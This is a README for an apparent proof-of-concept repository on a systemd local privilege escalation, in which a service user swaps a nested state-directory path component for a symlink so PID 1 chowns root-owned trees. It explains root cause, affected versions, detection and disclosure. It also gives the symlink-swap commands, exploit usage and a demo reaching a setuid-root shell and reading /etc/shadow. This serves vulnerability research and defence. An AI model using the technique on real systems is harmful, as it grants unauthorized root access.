# systemd nested service-directory symlink → local root

**A local privilege-escalation bug in systemd's service-directory setup**: when a non-root system
unit declares a *nested* service directory (`StateDirectory=app app/data/db`, or on systemd
254–256 `StateDirectory=app app/data`), its service user can replace a path component with a
symlink. On the next unit start, PID 1 follows that symlink and recursively `chown()`s an
arbitrary root-owned directory tree to the service user. The attacker can then overwrite a
file root executes — or, on v254–v256, target a root-owned directory such as `/etc` or
`/etc/sudoers.d` directly — and obtain **root code execution**.

| | |
|---|---|
| **Component** | systemd PID 1 / `systemd-executor` — `setup_exec_directory()` |
| **Class** | Local privilege escalation via symlink following in a privileged recursive `chown` (CWE-59 / CWE-732) |
| **Attacker** | unprivileged user that a **system** unit runs as (`User=`, not `root`); requires code execution as that user |
| **Impact** | **root code execution** (demonstrated live; setuid-root shell, `/etc/shadow` read) |
| **Affected** | **2-level** nested (`X X/Y/Z`): every unfixed systemd from the 2017 recursive-chown code through **v262.2** (latest stable) and **v263-rc3**; **1-level** nested (`X X/Y`): **v254–v256** (incl. **Ubuntu 24.04 LTS**, systemd 255.4) |
| **Fixed** | **main only** — commit `ac927fce28` / PR [#45385](https://github.com/systemd/systemd/pull/45385) ("core: pin nested service directories before changing ownership", merged 2026-12-15); **not** in v262.2, v263-rc3, `v262-stable`, `v260-stable` as of 2026-12-17 |
| **CVE** | **none assigned** as of 2026-12-17 (checked NVD + GitHub security advisories); see [Disclosure](#disclosure--cve-status) — this is a *fixed-in-main-only, unassigned* bug, **not a 0-day** |
| **Verified** | 2-level: Debian unstable `systemd 263~rc3-1` · 1-level: Ubuntu 24.04 `systemd 255.4-1ubuntu8.19` |

> **Intended use.** Research and defensive testing on systems you own or are explicitly
> authorized to test. The scripts are lab/PoC code. The vulnerable unit configuration is a
> precondition (it requires root to create); the exploit does not create it. See
> [Disclosure](#disclosure--cve-status) before publishing or deploying.

---

**Author:** [Digi-Worm](https://github.com/Digi-Worm) · **Date:** 2026-12-17

## TL;DR

```bash
# as the unprivileged user the vulnerable unit runs as (no sudo, no root):
./exploit/exploit.sh
# ... -> root@debian:~#   (setuid root shell, euid=0)
```

The exploit auto-detects the vulnerable unit and the applicable variant, swaps the path
component for a symlink to the root-owned target, restarts the unit (kill + `Restart=always`),
waits for PID 1's recursive `chown`, overwrites the root-executed helper, waits for the root
timer, restores the state directory and `exec`s a setuid-root shell.

**Demo video (2:46, real recorded session replayed):** [`exploit/root-demo.mp4`](exploit/root-demo.mp4)

```
testuser@debian:~$ ./exploit.sh
[+] vulnerable unit found:   victim-app.service  (User=testuser)  [StateDirectory; 2-level (intermediate symlink)]
[+] PID1 recursively chowned /opt/rootsvc/db (and its contents) to testuser
[+] overwriting root-executed helper(s) with root payload
[+] root executed the payload: PAYLOAD-EXECUTED-AS-ROOT uid=0 user=root
[+] setuid-root shell created: -rwsr-xr-x 1 root root 1417520 /var/tmp/.rootshell
==============================================================
  ROOT ACCESS GAINED
==============================================================
root@debian:~# id
uid=1000(testuser) gid=1000(testuser) euid=0(root) groups=1000(testuser)
root@debian:~# whoami
root
root@debian:~# head -1 /etc/shadow
root:*:20780::99999:7:::
```

---

## Affected versions — two variants

The bug has two exploitable shapes; which one applies depends on the systemd version.

| systemd | 1-level `X X/Y` (e.g. `app app/data`) | 2-level `X X/Y/Z` (e.g. `app app/data/db`) | why |
|---|---|---|---|
| ≤ v253 (249, 252, …) | not exploitable | **exploitable** | `path_chown_recursive()` opens `O_NOFOLLOW`; that protects only the final component — intermediate symlinks are followed |
| **v254, v255, v256** (Ubuntu 24.04 LTS = 255.x) | **exploitable** | **exploitable** | `AT_SYMLINK_FOLLOW` added to the call; **no** final-component `O_NOFOLLOW` pre-check yet → even the final component is followed |
| v257 … v262.2 / v263-rc3 (unfixed) | not exploitable | **exploitable** | `is_idmapping_supported()` opens the final component with `O_NOFOLLOW` → `-ELOOP` → `238/STATE_DIRECTORY`; intermediate symlink still followed |
| main after `ac927fce28` (PR #45385) | fixed | fixed | walks descendants from the outer directory fd without following symlinks |

Version history: the recursive chown was introduced in 2017 (`a1164ae380`, `path_chown_recursive()`
opened `O_NOFOLLOW`); **v254** added `AT_SYMLINK_FOLLOW` to the call; **v257** added
`is_idmapping_supported()`'s final-component `O_NOFOLLOW`; **PR #45385** (merged 2026-12-15)
pins the nested directory fds and stops following any symlinks.

Verified live on both variants — see [`poc/`](poc/) and the [demo](exploit/root-demo.mp4).

---

## Root cause

```c
/* systemd v262.2 src/core/exec-invoke.c:3300  (v263-rc3: :3820) — before the fix */
r = path_chown_recursive(target_dir, chown_uid, chown_gid,
                         context->dynamic_user ? 01777 : 07777,
                         AT_SYMLINK_FOLLOW);   /* follows the symlink */
```

`setup_exec_directory()` processes every entry of `StateDirectory=` / `RuntimeDirectory=` /
`CacheDirectory=` / `LogsDirectory=` (not `ConfigurationDirectory=`). For a non-root unit:

1. the **outer** entry (e.g. `app`) is created and chowned to the service user
   (`/var/lib/app` → `user:user`), so the service user can modify its contents;
2. the **nested** entry (e.g. `app/data/db`) is built as a path under the outer directory; the
   intermediate components (`data`) are created root-owned, the leaf (`db`) is chowned to the
   service user;
3. before the chown, `chmod_and_chown(target_dir, …)` opens `O_PATH|O_NOFOLLOW` — for a symlink
   this is a no-op and does **not** reject it;
4. on v257+, `is_idmapping_supported(target_dir)` opens the **final** component with
   `O_NOFOLLOW`, which rejects only a symlink in the final position (`-ELOOP` → exit
   `238/STATE_DIRECTORY`) — an **intermediate** symlink is opened through and followed;
5. `path_chown_recursive(target_dir, …, AT_SYMLINK_FOLLOW)` then opens the path following the
   symlink, sees a root-owned directory, and recursively chowns the whole tree to the service
   user.

On v254–v256 step 4 does not exist, so a **final**-position symlink is followed as well.

**The fix** (`ac927fce28`, PR #45385) walks the descendants from the configured outer
directory fd without following symlinks and uses the pinned directory for mode, ownership,
ID-mapping and quota operations. The PR also adds a regression test
(`TEST-23-UNIT-FILE.statedir.sh`: nested symlinks must fail with `238` and leave the canary
root-owned) and documents that components below the outer directory must be directories, not
symlinks (`man/systemd.exec.xml`).

### Why a service user can do this

```
/var/lib/app/            user:user     ← outer entry; owned by the service user (attacker)
└─ data/                 root:root     ← intermediate component; attacker can rename it
   └─ db/                user:user     ← leaf
```

The attacker runs `mv data data.old && ln -s /opt/rootsvc data` (allowed: `/var/lib/app` is
theirs). On the next start (`Restart=always`, timer, boot, …) PID 1 resolves
`/var/lib/app/data/db` through the symlink to `/opt/rootsvc/db` and recursively chowns that
root-owned tree to the service user.

---

## Exploitation

### Preconditions (the vulnerable configuration)

* A **system** unit (not a `--user` unit) with `User=<unprivileged user>` (the attacker) and a
  nested service-directory entry:
  * **2-level** `StateDirectory=app app/data/db` (also `RuntimeDirectory=`, `CacheDirectory=`,
    `LogsDirectory=` variants) — works on any unfixed systemd;
  * **1-level** `StateDirectory=app app/data` — works on systemd v254–v256 (e.g. Ubuntu 24.04).
* A **root-owned directory tree** containing a file root executes (the lab uses
  `/opt/rootsvc[/db]/root-helper.sh` run by a root timer every 2 s; in the real world: a
  root-run helper/script, a cron/sudoers drop-in dir, another service's root-owned artefact, …).
  * 2-level: the tree is `<TARGET>/<rest>` (e.g. `.../db`). If the leaf happens to be `etc`,
    `root`, `home`, `usr`, `var`, … the attacker can point the symlink at `/` and chown that
    top-level directory directly.
  * 1-level: the target is any root-owned directory (e.g. `/etc`, `/etc/sudoers.d`,
    `/etc/cron.d`, `/opt/rootsvc`).
* The unit (re)starts after the swap. In the lab: `Restart=always` and the exploit kills the
  service process.

> The exploit does **not** create the vulnerable configuration. Creating a system unit / a
> root-owned directory / a root timer requires root; that is the target's precondition.

### Running it

```bash
# in the lab (docker): build + start the vulnerable node, then connect as testuser
cd exploit
./run_lab.sh
docker exec -it -u testuser -w /home/testuser sd-exploit2 bash -i
./exploit.sh                       # -> root@debian:~#
```

`exploit.sh` is self-contained (bash + coreutils). It auto-detects the unit by scanning
`/etc/systemd/system`, `/run/systemd/system`, `/usr/lib/systemd/system` for a unit whose
`User=` is the current user and whose service-directory directive has an exploitable nested
shape. Options: `TARGET=/path/to/root-owned-dir ./exploit.sh`.

### Running it on a host (optional, modifies the host — needs sudo)

To reproduce the precondition on a Kali host (systemd `262.2-1`, vulnerable):

```bash
sudo bash exploit/setup_host_kali.sh      # victim-app.service + /opt/rootsvc + root-helper.timer
./exploit/exploit.sh                      # as your normal user -> root shell
sudo bash exploit/teardown_host_kali.sh   # remove the demo unit, helper and setuid shell
```

---

## Detection / exposure check

[`exploit/check_nested_units.sh`](exploit/check_nested_units.sh) (read-only, any user):

```bash
./check_nested_units.sh
# host systemd major version: 262  (1-level nested entries are NOT exploitable here)
# VULNERABLE (2-level): /etc/systemd/system/foo.service  StateDirectory='app' + 'app/data/db'  user=appuser
# or: RESULT: no nested service-directory unit found on this host.
```

* flags the **2-level** shape on any unfixed systemd;
* flags the **1-level** shape only on systemd **v254–v256**;
* ignores root-only units (`User=root`, no `User=`) and `ConfigurationDirectory=`.

### Real-world prevalence

Nested service-directory entries are supported/documented but uncommon. Base rates from a
Debian-wide source search and Ubuntu 24.04 package inspection:

* **2-level** shape (`X X/Y/Z`): **0** occurrences in Debian's source archive outside
  systemd's own tests.
* **1-level** shape (`X X/Y`) in real packages: `passim` (`StateDirectory=passim passim/data`,
  `User=passim`; not in Ubuntu 24.04) and freeradius' upstream `redhat/radiusd.service`
  (`RuntimeDirectory=radiusd radiusd/tmp`, `User=radiusd`; Ubuntu 24.04 ships the Debian unit
  with a single `RuntimeDirectory=freeradius`); `gssproxy` runs as root (not exploitable).
* So packaged services are essentially not affected on stock Debian/Ubuntu/RHEL; exposure is
  custom/in-house units declaring a parent + nested child (or a vendor unit doing so) on a
  supported, unfixed systemd.

---

## Lab reproduction

The lab is a privileged Docker container booted with systemd as PID 1:

* `exploit/Dockerfile` — Debian unstable with systemd `263~rc3-1`, `victim-app.service`
  (`User=testuser`, `Restart=always`, `StateDirectory=app app/data/db`), a root helper
  `/opt/rootsvc/db/root-helper.sh` and `root-helper.timer` running it as root every 2 s.
* `exploit/run_lab.sh` — build image, start container (`--privileged --cgroupns=host`,
  cgroup2 mount, `/run` tmpfs), install `exploit.sh` for `testuser`.
* [`poc/`](poc/) — the primitive PoCs: ownership chown (`poc_systemd_nested_symlink_lpe.sh`)
  and end-to-end root execution (`poc_systemd_root_exec.sh`, log `evidence-root-exec.log`).
  The 2-level variant ran on the Debian unstable lab; the 1-level variant was tested with the
  same technique on Ubuntu 24.04 (`StateDirectory=app app/data`, target `/opt/rootsvc`).

---

## Disclosure & CVE status

Checked on **2026-12-17**:

| What | Status |
|---|---|
| Upstream fix | **PR [systemd/systemd#45385](https://github.com/systemd/systemd/pull/45385)**, opened 2026-12-11 by `bluca`, **merged 2026-12-15**; commit `ac927fce28` (author date 2026-12-02, committer 2026-12-14). Labels: `documentation, pid1, util-lib, tests, claude-review` — **no security label, no CVE reference**; only an automated review comment. |
| CVE / GHSA | **none assigned** in NVD (`keywordSearch=systemd` Oct–Dec 2026 → 13 entries, none matching; `StateDirectory`/`ac927fce28`/`path_chown_recursive` → 0) or in GitHub's `systemd/systemd` security advisories (19 listed, none matching). |
| Still unfixed in releases | v262.2 (latest stable), v263-rc3 (2026-12-11, 60 commits before the fix), `v262-stable` (same file as v262.2), `v260-stable`; no stable backport as of 2026-12-17. |
| Bug class | Not new: symlink in a non-terminal path component during a privileged recursive operation — cf. **CVE-2018-6954** (`systemd-tmpfiles` ≤237), CVE-2017-18078, CVE-2025-27591 (`below`), CVE-2026-3888 (snap-confine/tmpfiles). Those are different components/components, not this `setup_exec_directory()` path. |
| Novelty | **Narrow**: no CVE/advisory/write-up describes this specific path; the only public trace is the fix PR/commit. |
| 0-day? | **No.** The fix is public on `main` since 2026-12-15; this write-up was produced after the fix was merged (derived from the fix diff), not before disclosure. |

**If you want a CVE:** report to the systemd security process
([`docs/SECURITY.md`](https://github.com/systemd/systemd/blob/main/docs/SECURITY.md):
`systemd-security@redhat.com` or a private GitHub security advisory; they coordinate with
distributions and a CNA), or to MITRE/Red Hat CNA / the distro security teams. Include
PR #45385 + `ac927fce28`, the affected-version matrix above, the two live PoCs and the
preconditions. Be upfront: upstream merged the fix as a non-security-labelled hardening PR,
and the trigger is configuration-dependent (local, attacker must already be the service
user) — expect a moderate severity (CVSS roughly 6.5–7.8) and possible pushback that it is
hardening. Do **not** call it a 0-day or claim a CVE is "assigned"; coordinating with
upstream/distros first avoids duplicate/conflicting reports.

---

## Repository layout

```
README.md                      this write-up
DISCLOSURE.md                  timeline, CVE status, reporting pointers
exploit/
  exploit.sh                   single-file exploit (auto-detects 1-level/2-level variant)
  check_nested_units.sh        read-only exposure checker (version-aware)
  setup_host_kali.sh           optional: install the vulnerable precondition on Kali (sudo)
  teardown_host_kali.sh        remove it + the setuid shell (sudo)
  Dockerfile, run_lab.sh       vulnerable lab node (Debian unstable, systemd 263~rc3-1)
  root-demo.mp4                narrated demo (2:46) — real recorded session replayed
poc/
  poc_systemd_nested_symlink_lpe.sh   step-by-step ownership-primitive PoC
  poc_systemd_root_exec.sh            end-to-end root code execution demo
  evidence-sd-lpe.log          captured transcript (before/after ownership, secret read, dir write)
  evidence-root-exec.log       captured transcript (ROOT-COMPROMISED … uid=0 user=root)
```

## References

* Fix PR: <https://github.com/systemd/systemd/pull/45385> — commit
  `ac927fce28dd04840e7cbb6297d1d9d7b7d92442`
* Fix commit introducing the recursive chown: `a1164ae3805646048d4712f5a9e2de16b6faf6fa`
  (2017)
* systemd security policy: `docs/SECURITY.md` in systemd/systemd
* Related bug class: CVE-2018-6954 (systemd-tmpfiles non-terminal symlink), CVE-2017-18078,
  CVE-2025-27591, CVE-2026-3888

## License

No license is granted for the exploit code; the write-up may be cited with attribution.
